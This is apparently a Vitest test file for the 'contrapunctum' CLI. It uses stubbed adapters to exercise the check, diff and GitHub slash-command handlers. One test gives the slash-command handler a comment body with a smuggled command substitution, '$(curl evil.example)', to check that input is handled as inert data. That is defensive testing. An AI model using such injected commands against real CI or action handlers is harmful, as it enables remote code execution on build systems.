import { describe, expect, it } from 'vitest';
import { CliApplication } from '../../packages/cli/src/domain/application.js';
import type {
  CompileResult,
  FileEntry,
  GraphvizJson0,
  GraphvizLayoutEngine,
  ModelCompiler,
  RefFileSystem,
  ResolvedRef,
  SvgRenderOptions,
  VirtualFile,
} from '../../packages/cli/src/domain/contracts.js';
import type {
  ArtifactFileWriter,
  BoundServerHandle,
  CliOutputWriter,
  ConfigFileReader,
  LocalSpaRequestHandler,
  LocalSpaServer,
  PublishedCommentReceipt,
  PullRequestRefs,
  RepoPermissionLevel,
  SlashActionGitHubPort,
} from '../../packages/cli/src/domain/ports.js';

class MemoryOutputWriter implements CliOutputWriter {
  stdout = '';
  stderr = '';
  writeStdout(chunk: string): void {
    this.stdout += chunk;
  }
  writeStderr(chunk: string): void {
    this.stderr += chunk;
  }
}

class MemoryConfigReader implements ConfigFileReader {
  constructor(private readonly files: Record<string, string>) {}
  async exists(path: string): Promise<boolean> {
    return Object.hasOwn(this.files, path);
  }
  async readText(path: string): Promise<string> {
    const text = this.files[path];
    if (text === undefined) throw new Error(`Missing config ${path}`);
    return text;
  }
}

class MemoryArtifactWriter implements ArtifactFileWriter {
  written: Record<string, string> = {};
  async writeFile(path: string, content: string): Promise<void> {
    this.written[path] = content;
  }
}

class MemoryRefFS implements RefFileSystem {
  constructor(private readonly refs: Record<string, Record<string, string>>) {}
  async resolveRef(ref: string): Promise<ResolvedRef> {
    if (!Object.hasOwn(this.refs, ref)) {
      throw new Error(`Unknown git ref: ${ref}`);
    }
    return { inputRef: ref, sha: `sha-${ref}` };
  }
  async listFiles(ref: ResolvedRef): Promise<readonly FileEntry[]> {
    const tree = this.refs[ref.inputRef] ?? {};
    return Object.keys(tree)
      .sort()
      .map((path) => ({ path, blobSha: `blob-${path}` }));
  }
  async readFile(ref: ResolvedRef, path: string): Promise<string> {
    const content = this.refs[ref.inputRef]?.[path];
    if (content === undefined) throw new Error(`Missing ${path} at ${ref.inputRef}`);
    return content;
  }
}

class StubModelCompiler implements ModelCompiler {
  async compile(ref: ResolvedRef, files: readonly VirtualFile[]): Promise<CompileResult> {
    const c4 = files.find((f) => f.path.endsWith('.c4'));
    if (!c4) return { snapshot: null, diagnostics: [] };
    if (c4.content.includes('INVALID_SYNTAX')) {
      return {
        snapshot: null,
        diagnostics: [{ code: 'SYNTAX_ERROR', severity: 'error', file: c4.path, line: 2, message: 'Syntax error' }],
      };
    }
    const elements = [
      {
        fqn: 'c1.sys',
        kind: 'system',
        title: 'Sys',
        parentFqn: null,
        tags: [],
        metadata: {},
        sourceRange: { file: c4.path, startLine: 1, endLine: 10 },
      },
      {
        fqn: 'c1.sys.c2.api',
        kind: 'container',
        title: 'API',
        parentFqn: 'c1.sys',
        tags: [],
        metadata: {},
        sourceRange: { file: c4.path, startLine: 2, endLine: 9 },
      },
      {
        fqn: 'c1.sys.c2.api.c3.billing',
        kind: 'component',
        title: 'Billing',
        parentFqn: 'c1.sys.c2.api',
        tags: [],
        metadata: { source: ['src/billing/index.ts'] },
        sourceRange: { file: c4.path, startLine: 4, endLine: 6 },
      },
    ];
    const relations = c4.content.includes('ADDED_REL')
      ? [
          {
            source: 'c1.sys.c2.api.c3.billing',
            target: 'c1.sys.c2.api',
            kind: 'calls',
            title: 'Uses',
            sourceRange: { file: c4.path, startLine: 8, endLine: 8 },
          },
        ]
      : [];
    return {
      snapshot: { ref: ref.sha, elements, relations },
      diagnostics: [],
    };
  }
  async dispose(): Promise<void> {}
}

class StubLayoutEngine implements GraphvizLayoutEngine {
  async layoutSvg(_dot: string, options: SvgRenderOptions): Promise<string> {
    return `<svg data-theme="${options.theme}"><g><text>+</text></g></svg>`;
  }
  async layoutJson(): Promise<GraphvizJson0> {
    return {
      name: 'G',
      bb: '0,0,200,100',
      objects: [{ _gvid: 0, name: 'c1.sys.c2.api.c3.billing', pos: '100,50' }],
      edges: [],
    };
  }
}

class StubSpaServer implements LocalSpaServer {
  startedUrl = '';
  stopped = false;
  lastHandler: LocalSpaRequestHandler | null = null;
  async start(_bind: unknown, handler: LocalSpaRequestHandler): Promise<BoundServerHandle> {
    this.lastHandler = handler;
    this.startedUrl = 'http://127.0.0.1:41999';
    return { url: this.startedUrl, port: 41999 };
  }
  async stop(): Promise<void> {
    this.stopped = true;
  }
  async openBrowser(): Promise<void> {}
}

class StubGitHubPort implements SlashActionGitHubPort {
  postedBodies: string[] = [];
  constructor(private readonly permission: RepoPermissionLevel) {}
  async getCollaboratorPermission(): Promise<RepoPermissionLevel> {
    return this.permission;
  }
  async getPullRequestMeta(): Promise<PullRequestRefs> {
    return { baseRef: 'main', headRef: 'feat', baseSha: 'base', headSha: 'head' };
  }
  async postIssueComment(_o: string, _r: string, _pr: number, body: string): Promise<PublishedCommentReceipt> {
    this.postedBodies.push(body);
    return { id: 1, htmlUrl: 'https://github.com/acme/widget/pull/42#issuecomment-1' };
  }
}

describe('T4 Pure Command Strategy Handlers', () => {
  it('check --json emits exit 0 on valid repo and exit 1 on DANGLING_SOURCE / UNMAPPED_FILE', async () => {
    const out = new MemoryOutputWriter();
    const app = new CliApplication({
      output: out,
      configReader: new MemoryConfigReader({
        'contrapunctum.config.json': JSON.stringify({
          coveredGlobs: ['src/**/*.ts'],
          ignoreGlobs: ['**/*.test.ts'],
        }),
      }),
      artifactWriter: new MemoryArtifactWriter(),
      worktreeFs: new MemoryRefFS({
        HEAD: {
          'architecture/model.c4': 'c3.billing',
          'src/billing/index.ts': 'export const x = 1;',
          'src/billing/index.test.ts': 'test',
        },
      }),
      gitFs: new MemoryRefFS({}),
      compiler: new StubModelCompiler(),
      layoutEngine: new StubLayoutEngine(),
      spaServer: new StubSpaServer(),
    });

    const codeOk = await app.run(['check', '--json']);
    expect(codeOk.toNumeric()).toBe(0);
    expect(out.stderr).toBe('');
    expect(JSON.parse(out.stdout).ok).toBe(true);

    const outDrift = new MemoryOutputWriter();
    const appDrift = new CliApplication({
      output: outDrift,
      configReader: new MemoryConfigReader({
        'contrapunctum.config.json': JSON.stringify({ coveredGlobs: ['src/**/*.ts'] }),
      }),
      artifactWriter: new MemoryArtifactWriter(),
      worktreeFs: new MemoryRefFS({
        HEAD: {
          'architecture/model.c4': 'c3.billing',
          'src/orphan/handler.ts': 'export const y = 2;',
        },
      }),
      gitFs: new MemoryRefFS({}),
      compiler: new StubModelCompiler(),
      layoutEngine: new StubLayoutEngine(),
      spaServer: new StubSpaServer(),
    });
    const codeDrift = await appDrift.run(['check', '--json']);
    expect(codeDrift.toNumeric()).toBe(1);
    const parsed = JSON.parse(outDrift.stdout);
    expect(parsed.ok).toBe(false);
    expect(parsed.diagnostics.map((d: { code: string }) => d.code)).toEqual(['DANGLING_SOURCE', 'UNMAPPED_FILE']);
  });

  it('check --ref missing returns exit 2', async () => {
    const out = new MemoryOutputWriter();
    const app = new CliApplication({
      output: out,
      configReader: new MemoryConfigReader({}),
      artifactWriter: new MemoryArtifactWriter(),
      worktreeFs: new MemoryRefFS({}),
      gitFs: new MemoryRefFS({}),
      compiler: new StubModelCompiler(),
      layoutEngine: new StubLayoutEngine(),
      spaServer: new StubSpaServer(),
    });
    const code = await app.run(['check', '--json', '--ref', 'does-not-exist']);
    expect(code.toNumeric()).toBe(2);
    expect(out.stdout).toBe('');
  });

  it('diff handles base..head SVG + --layout-bundle and base..base zero-delta (M3.3)', async () => {
    const out = new MemoryOutputWriter();
    const artifacts = new MemoryArtifactWriter();
    const app = new CliApplication({
      output: out,
      configReader: new MemoryConfigReader({}),
      artifactWriter: artifacts,
      worktreeFs: new MemoryRefFS({}),
      gitFs: new MemoryRefFS({
        base: { 'architecture/model.c4': 'base' },
        head: { 'architecture/model.c4': 'ADDED_REL' },
      }),
      compiler: new StubModelCompiler(),
      layoutEngine: new StubLayoutEngine(),
      spaServer: new StubSpaServer(),
    });

    const code = await app.run(['diff', 'base..head', '--format', 'svg', '--layout-bundle', '/tmp/b.json']);
    expect(code.toNumeric()).toBe(0);
    expect(out.stdout).toContain('<svg');
    expect(JSON.parse(artifacts.written['/tmp/b.json'] ?? '{}').schemaVersion).toBe('1.0');

    const zeroOut = new MemoryOutputWriter();
    const zeroApp = new CliApplication({
      output: zeroOut,
      configReader: new MemoryConfigReader({}),
      artifactWriter: new MemoryArtifactWriter(),
      worktreeFs: new MemoryRefFS({}),
      gitFs: new MemoryRefFS({ base: { 'architecture/model.c4': 'base' } }),
      compiler: new StubModelCompiler(),
      layoutEngine: new StubLayoutEngine(),
      spaServer: new StubSpaServer(),
    });
    const zeroCode = await zeroApp.run(['diff', 'base..base', '--format', 'svg']);
    expect(zeroCode.toNumeric()).toBe(0);
    expect(zeroOut.stdout).toContain('<svg');
  });

  it('action slash-command posts only when authorized and ignores read-only / non-PR', async () => {
    const readOnlyGh = new StubGitHubPort('read');
    const out1 = new MemoryOutputWriter();
    const app1 = new CliApplication({
      output: out1,
      configReader: new MemoryConfigReader({}),
      artifactWriter: new MemoryArtifactWriter(),
      worktreeFs: new MemoryRefFS({}),
      gitFs: new MemoryRefFS({
        base: { 'architecture/model.c4': 'b' },
        head: { 'architecture/model.c4': 'ADDED_REL' },
      }),
      compiler: new StubModelCompiler(),
      layoutEngine: new StubLayoutEngine(),
      spaServer: new StubSpaServer(),
      githubPort: readOnlyGh,
      slashEnv: {
        isPullRequest: true,
        authorAssociation: 'COLLABORATOR',
        commentBody: '/c4 impact',
        owner: 'acme',
        repo: 'widget',
        prNumber: 42,
        actor: 'reader',
        studioBaseUrl: 'https://studio.example',
      },
    });
    expect((await app1.run(['action', 'slash-command'])).toNumeric()).toBe(0);
    expect(readOnlyGh.postedBodies).toHaveLength(0);

    const writeGh = new StubGitHubPort('write');
    const out2 = new MemoryOutputWriter();
    const app2 = new CliApplication({
      output: out2,
      configReader: new MemoryConfigReader({}),
      artifactWriter: new MemoryArtifactWriter(),
      worktreeFs: new MemoryRefFS({}),
      gitFs: new MemoryRefFS({
        base: { 'architecture/model.c4': 'b' },
        head: { 'architecture/model.c4': 'ADDED_REL' },
      }),
      compiler: new StubModelCompiler(),
      layoutEngine: new StubLayoutEngine(),
      spaServer: new StubSpaServer(),
      githubPort: writeGh,
      slashEnv: {
        isPullRequest: true,
        authorAssociation: 'COLLABORATOR',
        commentBody: '/c4 impact $(curl evil.example)',
        owner: 'acme',
        repo: 'widget',
        prNumber: 42,
        actor: 'writer',
        studioBaseUrl: 'https://studio.example',
      },
    });
    expect((await app2.run(['action', 'slash-command'])).toNumeric()).toBe(0);
    expect(writeGh.postedBodies).toHaveLength(1);
    expect(writeGh.postedBodies[0]).toContain('https://studio.example/gh/acme/widget/pull/42');
  });
});
